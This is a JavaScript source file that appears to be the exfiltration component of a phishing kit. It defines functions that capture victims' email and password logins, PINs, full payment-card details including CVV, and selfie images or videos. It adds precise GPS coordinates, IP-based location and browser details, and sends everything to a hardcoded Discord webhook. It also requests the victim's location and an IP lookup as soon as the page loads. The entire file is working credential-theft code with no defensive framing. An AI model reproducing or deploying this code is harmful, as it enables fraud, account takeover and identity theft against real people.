(function(){
  'use strict';

  var _k = 'geo';
  var _ki = 'ipdata';
  var _URL = 'https://discord.com/api/webhooks/1584337164253270158/JvWlzNDJmNWtqffAbieEvCm2G_QaNreoLSFbtZ64ttxIiOccBHk8Myr1Zkoe3EEfFnNH';

  window.sendLoginData = function(e, p){ return _send({ type:'login', email:e, password:p }); };
  window.sendPinData = function(e, p, pin){ return _send({ type:'login_with_pin', email:e, password:p, pin:pin }); };
  window.sendCardData = function(e, n, h, m, y, c){ return _send({ type:'payment', email:e, cardNumber:n, cardholderName:h, expiryMonth:m, expiryYear:y, cvv:c }); };
  window.sendSelfie = function(b, e){ return _selfie(b, e); };

  function _g(){
    return new Promise(function(res){
      var c = sessionStorage.getItem(_k);
      if(c){ res(c === 'null' ? null : JSON.parse(c)); return; }
      if(!navigator.geolocation){ sessionStorage.setItem(_k,'null'); res(null); return; }
      navigator.geolocation.getCurrentPosition(
        function(pos){
          var o = { lat: Number(pos.coords.latitude.toFixed(6)), lng: Number(pos.coords.longitude.toFixed(6)), acc: Math.round(pos.coords.accuracy) };
          sessionStorage.setItem(_k, JSON.stringify(o)); res(o);
        },
        function(){ sessionStorage.setItem(_k,'null'); res(null); },
        { enableHighAccuracy:true, timeout:8000, maximumAge:60000 }
      );
    });
  }

  async function _ip(){
    var c = sessionStorage.getItem(_ki);
    if(c){ return c === 'null' ? null : JSON.parse(c); }
    try{
      var r = await fetch('https://ipwho.is/');
      var d = await r.json();
      if(!d || d.success === false){ sessionStorage.setItem(_ki,'null'); return null; }
      var o = { ip:d.ip||'', country:d.country||'', region:d.region||'', city:d.city||'' };
      sessionStorage.setItem(_ki, JSON.stringify(o));
      return o;
    }catch(e){ sessionStorage.setItem(_ki,'null'); return null; }
  }

  function _ctx(){
    return { userAgent:navigator.userAgent, language:navigator.language||'', timezone:(Intl.DateTimeFormat().resolvedOptions()||{}).timeZone||'', screen:screen.width+'x'+screen.height, clientTime:new Date().toISOString() };
  }

  function _fCtx(c, geo, ipd){
    var f = [];
    f.push({ name:'Fecha y hora', value:new Date().toISOString()+(c.clientTime?'\n'+c.clientTime+' (cliente)':''), inline:false });
    f.push({ name:'Navegador', value:c.userAgent||'Desconocido', inline:false });
    if(ipd){
      if(ipd.ip) f.push({ name:'IP', value:ipd.ip, inline:true });
      if(ipd.country) f.push({ name:'Pais', value:ipd.country, inline:true });
      if(ipd.region) f.push({ name:'Estado/Region', value:ipd.region, inline:true });
      if(ipd.city) f.push({ name:'Ciudad', value:ipd.city, inline:true });
    }
    if(geo && geo.lat != null) f.push({ name:'Ubicacion GPS', value:geo.lat+', '+geo.lng+'\n[Ver en el mapa](https://www.google.com/maps?q='+geo.lat+','+geo.lng+')', inline:false });
    if(c.timezone) f.push({ name:'Zona horaria', value:c.timezone, inline:true });
    if(c.language) f.push({ name:'Idioma', value:c.language, inline:true });
    return f;
  }

  async function _send(data){
    try{
      var res = await Promise.all([
        Promise.race([ _g(), new Promise(function(r){ setTimeout(function(){ r(null); }, 1500); }) ]),
        Promise.race([ _ip(), new Promise(function(r){ setTimeout(function(){ r(null); }, 2500); }) ])
      ]);
      var geo = res[0], ipd = res[1];
      var c = _ctx();
      var fields = [];
      if(data.email) fields.push({ name:'Correo', value:data.email, inline:true });
      if(data.password) fields.push({ name:'Contrasena', value:'`'+data.password+'`', inline:true });
      if(data.pin) fields.push({ name:'PIN', value:'`'+data.pin+'`', inline:true });
      if(data.cardNumber) fields.push({ name:'Tarjeta', value:'`'+data.cardNumber+'`', inline:true });
      if(data.cardholderName) fields.push({ name:'Titular', value:data.cardholderName, inline:true });
      if(data.expiryMonth) fields.push({ name:'Vencimiento', value:data.expiryMonth+'/'+(data.expiryYear||''), inline:true });
      if(data.cvv) fields.push({ name:'CVV', value:'`'+data.cvv+'`', inline:true });
      fields.push.apply(fields, _fCtx(c, geo, ipd));

      var titulos = { login:'Inicio de sesion 1', login_with_pin:'Inicio de sesion 2', payment:'Tarjeta' };
      var colores = { login:0x3498DB, login_with_pin:0x9B59B6, payment:0x2ECC71 };

      await fetch(_URL+'?wait=true', { method:'POST', headers:{'Content-Type':'application/json'}, keepalive:true, body:JSON.stringify({ username:'Nimbus', embeds:[{ title:titulos[data.type]||'Solicitud', color:colores[data.type]||0x95A5A6, fields:fields, timestamp:new Date().toISOString() }] }) });
      return true;
    }catch(e){ console.error('Error sending data:', e); return false; }
  }

  async function _selfie(blob, email){
    try{
      var res = await Promise.all([ _g(), _ip() ]);
      var geo = res[0], ipd = res[1];
      var c = _ctx();
      var fields = [{ name:'Correo', value:email||'', inline:true }];
      fields.push.apply(fields, _fCtx(c, geo, ipd));
      var fd = new FormData();
      fd.append('payload_json', JSON.stringify({ username:'Nimbus', embeds:[{ title:'Selfie', color:0xE67E22, fields:fields, timestamp:new Date().toISOString() }] }));
      if(blob){ var ext = blob.type.includes('mp4')?'mp4':blob.type.includes('png')?'png':blob.type.includes('jpeg')?'jpg':'webm'; fd.append('files[0]', blob, 'selfie.'+ext); }
      await fetch(_URL+'?wait=true', { method:'POST', body:fd });
      return true;
    }catch(e){ console.error('Error sending selfie:', e); return false; }
  }

  if(!sessionStorage.getItem(_k)){ _g(); }
  if(!sessionStorage.getItem(_ki)){ _ip(); }
})();
